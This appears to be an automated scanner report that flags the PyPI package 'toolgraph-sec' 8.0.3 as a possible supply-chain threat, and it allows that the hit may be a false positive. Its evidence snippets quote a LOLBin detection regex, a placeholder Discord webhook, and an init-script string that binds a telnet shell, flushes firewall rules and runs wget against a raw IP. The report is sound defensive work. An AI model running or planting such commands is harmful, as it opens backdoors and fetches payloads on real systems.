# Suspicious package report: `toolgraph-sec` 8.0.3 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `toolgraph-sec` |
| Version | `8.0.3` |
| Ecosystem | pypi |
| Risk score | 89 / 100 (high) |
| Published | 2026-12-23T14:56:12Z |
| Scanned | 2026-12-24T13:42:21Z |
| Registry page | https://pypi.org/project/toolgraph-sec/8.0.3/ |

## Indicators

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `toolgraph_sec/analyzers/floss_qpdf_adapter.py`:

  ```text
  r"certutil(?:\.exe)?\s+-urlcache|bitsadmin|rundll32(?:\.exe)?|regsvr32(?:\.exe)?|"
  ```

- **suspicious-endpoint** (medium, +30): Hardcoded Discord webhook in package code.

  Evidence in `toolgraph_sec/analyzers/apk_cert_c2_extractor.py`:

  ```text
  + b"https://discord.com/api/webhooks/1234567890/syntheticPlaceholderToken\x00"
  ```

- **suspicious-endpoint** (medium, +20): URL with a raw IP address instead of a hostname.

  Evidence in `toolgraph_sec/analyzers/firmware_elf_iot_analyzer.py`:

  ```text
  init_script = b"#!/bin/sh\ntelnetd -l /bin/sh &\niptables -F && wget http://192.0.2.1/p\n"
  ```

- **sparse-metadata** (info, +4): Missing or placeholder repository URL.

## Suggested text for an upstream report

The pypi package `toolgraph-sec` version `8.0.3` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code downloads a file and then executes it or marks it executable.
- Hardcoded Discord webhook in package code.
- URL with a raw IP address instead of a hostname.
- Missing or placeholder repository URL.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Ftoolgraph-sec%408.0.3&package=pypi%2Ftoolgraph-sec%408.0.3
